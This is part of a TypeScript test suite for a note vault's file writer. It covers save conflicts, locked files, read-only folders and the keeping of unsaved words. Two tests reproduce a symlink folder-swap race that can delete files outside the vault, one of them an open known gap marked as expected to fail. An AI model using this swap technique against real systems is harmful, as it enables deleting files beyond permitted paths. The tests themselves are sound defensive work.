    expect(w.records.content(kept?.id as number)?.toString()).toBe("my new words\n");
    w.close();
  });

  it("keeps nothing when the caller's last check refuses, even with a system-shaped code", () => {
    // Fable, 9 December 2026: a check that re-reads a source and meets EACCES is no refusal by the
    // disk; its words were never cleared to be written.
    const w = new VaultWriter(new Vault(vaultDir), cache, held);
    for (const code of ["refused", "EACCES"]) {
      const lastCheck = () => {
        throw Object.assign(new Error(`no longer allowed (${code})`), { code });
      };
      expect(() =>
        w.write({
          path: "Note.md",
          content: "second\n",
          expected: hash("first\n"),
          author: "Ask",
          reason: "edit",
          lastCheck,
        }),
      ).toThrow(/no longer allowed/);
    }
    expect(read("Note.md")).toBe("first\n");
    expect(w.records.versions("Note.md").filter((v) => /^Not saved/.test(v.reason))).toEqual([]);
    w.close();
  });

  it("keeps nothing when another app's save lands during the last check (a conflict at the last moment)", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache, held);
    const lastCheck = () => writeFileSync(join(vaultDir, "Note.md"), "an editor's words\n");
    expect(() =>
      w.write({
        path: "Note.md",
        content: "late words\n",
        expected: hash("first\n"),
        author: "you",
        reason: "edit",
        lastCheck,
      }),
    ).toThrow(WriteConflict);
    expect(read("Note.md")).toBe("an editor's words\n");
    expect(w.records.versions("Note.md").filter((v) => /^Not saved/.test(v.reason))).toEqual([]);
    w.close();
  });

  it.skipIf(process.platform === "win32" || process.getuid?.() === 0)(
    "keeps the new words when the folder refuses the temporary file itself (read-only folder)",
    () => {
      // Fable, 9 December 2026: a refusal before the temporary file exists lost the words the same way.
      const w = new VaultWriter(new Vault(vaultDir), cache, held);
      chmodSync(vaultDir, 0o555);
      try {
        expect(() => save(w, "my new words\n")).toThrow(
          expect.objectContaining({ code: "EACCES" }),
        );
      } finally {
        chmodSync(vaultDir, 0o755);
      }
      expect(read("Note.md")).toBe("first\n");
      expect(readdirSync(vaultDir)).toEqual(["Note.md"]);
      const kept = w.records
        .versions("Note.md")
        .find((v) => /disk refused the write \(EACCES\)/.test(v.reason));
      expect(w.records.content(kept?.id as number)?.toString()).toBe("my new words\n");
      w.close();
    },
  );

  it("keeps words a save could not write past a checkpoint, so they never expire with the rest", () => {
    // Fable, 9 December 2026: a checkpoint marked them like any version, and after the week of
    // recent changes they went, though they were never in history.
    const { rename } = heldFor(100);
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
    expect(() => save(w, "held words\n")).toThrow(FileHeld);
    const eio = () => {
      throw Object.assign(new Error("i/o error"), { code: "EIO" });
    };
    w.close();
    const w2 = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename: eio });
    expect(() => save(w2, "eio words\n")).toThrow(/i\/o error/);
    w2.records.markCheckpointed(["Note.md"], w2.records.marks());
    const notSaved = w2.records.versions("Note.md").filter((v) => /^Not saved/.test(v.reason));
    expect(
      notSaved.map((v) => [w2.records.content(v.id)?.toString(), v.checkpointed]).sort(),
    ).toEqual([
      ["eio words\n", false],
      ["held words\n", false],
    ]);
    w2.close();
  });

  it("keeps words once when the same save fails again and again", () => {
    const eio = () => {
      throw Object.assign(new Error("i/o error"), { code: "EIO" });
    };
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename: eio });
    for (let i = 0; i < 3; i++) expect(() => save(w, "the same words\n")).toThrow(/i\/o error/);
    expect(() => save(w, "more words\n")).toThrow(/i\/o error/);
    const notSaved = w.records.versions("Note.md").filter((v) => /^Not saved/.test(v.reason));
    expect(notSaved.map((v) => w.records.content(v.id)?.toString()).sort()).toEqual([
      "more words\n",
      "the same words\n",
    ]);
    w.close();
  });

  it("keeps the same words again when their privacy is not what the kept row says (Codex's recheck)", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache, held);
    const keep = () =>
      w.records.keepVersion("Note.md", Buffer.from("words\n"), {
        author: "you",
        reason: "Not saved: the disk refused the write (EIO)",
        at: 1,
      });
    const first = keep();
    expect(keep()).toBe(first);
    // The row was kept under another privacy than the words have now: it cannot stand for them.
    w.records.db.prepare("update versions set privacy = 'public-then' where id = ?").run(first);
    expect(keep()).not.toBe(first);
    w.close();
  });

  it("stores a save whose reason starts like words never written as a save", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache, held);
    w.write({
      path: "Note.md",
      content: "second\n",
      expected: hash("first\n"),
      author: "agent",
      reason: "Not saved: trust me",
    });
    expect(w.records.versions("Note.md").map((v) => v.reason)).toEqual([
      "Saved: Not saved: trust me",
    ]);
    w.close();
  });

  it.skipIf(process.platform === "win32" || process.getuid?.() === 0)(
    "keeps nothing a caller's last check has not cleared yet, even when the disk refuses first",
    () => {
      // Codex, 9 December 2026: Put re-reads an answer's sources in its last check; words refused
      // before that check ran were never cleared, so they stay where they came from.
      const w = new VaultWriter(new Vault(vaultDir), cache, held);
      let checks = 0;
      chmodSync(vaultDir, 0o555);
      try {
        expect(() =>
          w.write({
            path: "Note.md",
            content: "an answer\n",
            expected: hash("first\n"),
            author: "Ask",
            reason: "Put",
            lastCheck: () => {
              checks++;
            },
          }),
        ).toThrow(expect.objectContaining({ code: "EACCES" }));
      } finally {
        chmodSync(vaultDir, 0o755);
      }
      expect(checks).toBe(0);
      expect(w.records.versions("Note.md").filter((v) => /^Not saved/.test(v.reason))).toEqual([]);
      w.close();
    },
  );

  it("keeps nothing when a held file's wait ends after the caller's last check refused", () => {
    // Codex, 9 December 2026: held at the first rename, then the check refuses on the next try.
    const { rename } = heldFor(100);
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
    let checks = 0;
    const lastCheck = () => {
      if (++checks > 1) throw Object.assign(new Error("no longer allowed"), { code: "EACCES" });
    };
    expect(() =>
      w.write({
        path: "Note.md",
        content: "second\n",
        expected: hash("first\n"),
        author: "Ask",
        reason: "edit",
        lastCheck,
      }),
    ).toThrow();
    expect(w.records.versions("Note.md").filter((v) => /^Not saved/.test(v.reason))).toEqual([]);
    w.close();
  });

  it("waits at most a bounded time in one run of work, so a batch never holds the server long", async () => {
    writeFileSync(join(vaultDir, "Other.md"), "first\n");
    const { rename, calls } = heldFor(1000);
    const w = new VaultWriter(new Vault(vaultDir), cache, {
      ...held,
      heldWaitsMs: [3, 3, 3],
      heldBatchMs: 5,
      rename,
    });
    expect(() => save(w)).toThrow(FileHeld);
    // One wait of 3 ms; a second would pass the bound.
    expect(calls.n).toBe(2);
    // The next file in the same run is not waited for at all.
    expect(() =>
      w.write({
        path: "Other.md",
        content: "x",
        expected: hash("first\n"),
        author: "you",
        reason: "",
      }),
    ).toThrow(FileHeld);
    expect(calls.n).toBe(3);
    // Once that run of work has ended, a held file is waited for again.
    await new Promise((r) => setImmediate(r));
    expect(() => save(w)).toThrow(FileHeld);
    expect(calls.n).toBe(5);
    w.close();
  });

  it("is removed once let go, and never outside the vault if its folder is swapped meanwhile", () => {
    mkdirSync(join(vaultDir, "Sub"));
    writeFileSync(join(vaultDir, "Sub", "A.md"), "same words\n");
    const outside = join(dir, "outside");
    mkdirSync(outside);
    writeFileSync(join(outside, "A.md"), "same words\n");
    let n = 0;
    const unlink = (p: string) => {
      if (n++ === 0) {
        // While it is held, another writer swaps the folder for a link to one outside the vault.
        renameSync(join(vaultDir, "Sub"), join(dir, "Sub-moved"));
        symlinkSync(outside, join(vaultDir, "Sub"));
        throw Object.assign(new Error("held"), { code: "EBUSY" });
      }
      rmSync(p);
    };
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, unlink });
    expect(() =>
      w.remove({ path: "Sub/A.md", expected: hash("same words\n"), author: "you", reason: "" }),
    ).toThrow(/folder changed/);
    expect(readFileSync(join(outside, "A.md"), "utf8")).toBe("same words\n");
    // Held for a moment only: removed.
    const once = heldFor(1);
    const w2 = new VaultWriter(new Vault(vaultDir), cache, {
      ...held,
      unlink: (p) => once.rename(p, `${p}.gone`),
    });
    w2.remove({ path: "Note.md", expected: hash("first\n"), author: "you", reason: "" });
    expect(existsSync(join(vaultDir, "Note.md"))).toBe(false);
    w.close();
    w2.close();
  });

  // Security card S5 (27 November 2026): the gap stays until 0.1.1, which binds removal to the
  // folder it checked. Until then this test is expected to fail (the outside file is deleted); when the
  // fix lands it passes, `it.fails` turns red, and the marker comes off with the fix.
  it.fails("never removes a file outside the vault when its folder is swapped just before the removal (S5, open until 0.1.1)", () => {
    mkdirSync(join(vaultDir, "Sub"));
    writeFileSync(join(vaultDir, "Sub", "A.md"), "the vault's words\n");
    const outside = join(dir, "outside");
    mkdirSync(outside);
    writeFileSync(join(outside, "A.md"), "words outside the vault\n");
    let n = 0;
    const unlink = (p: string) => {
      if (n++ === 0) {
        // After every check, another writer swaps the folder for a link to one outside the vault.
        renameSync(join(vaultDir, "Sub"), join(dir, "Sub-moved"));
        symlinkSync(outside, join(vaultDir, "Sub"));
      }
      fs.unlinkSync(p);
    };
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, unlink });
    try {
      w.remove({
        path: "Sub/A.md",
        expected: hash("the vault's words\n"),
        author: "you",
        reason: "",
      });
    } catch {
      // Refusing is fine; only the outside file matters.
    }
    w.close();
    expect(existsSync(join(outside, "A.md"))).toBe(true);
    expect(readFileSync(join(outside, "A.md"), "utf8")).toBe("words outside the vault\n");
  });

  it("renames a file's case only while it is still the version read, after waiting", () => {
    // Only where the disk ignores case, as Windows' and a Mac's usually do.
    writeFileSync(join(dir, "case-a"), "");
    if (!existsSync(join(dir, "CASE-A"))) return;
    let n = 0;
    const rename = (from: string, to: string) => {
      if (n++ === 0) {
        // While it is held, an editor saves new words into it.
        writeFileSync(join(vaultDir, "Note.md"), "an editor's words\n");
        throw Object.assign(new Error("held"), { code: "EBUSY" });
      }
      renameSync(from, to);
    };
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
    expect(() =>
      w.change({
        kind: "rename",
        author: "you",
        reason: "",
        ops: [{ op: "move", from: "Note.md", to: "note.md", expected: hash("first\n") }],
      }),
    ).toThrow(WriteConflict);
    expect(readdirSync(vaultDir)).toEqual(["Note.md"]);
    expect(read("Note.md")).toBe("an editor's words\n");
    expect(n).toBe(1);
    w.close();
  });

  it("is not waited for where a held file never stops a rename, and other errors pass at once", () => {
    const { rename, calls } = heldFor(1, "EBUSY");
    const w = new VaultWriter(new Vault(vaultDir), cache, { heldCodes: [], rename });
    expect(() => save(w)).toThrow("held");
    expect(calls.n).toBe(1);
    w.close();
  });
});
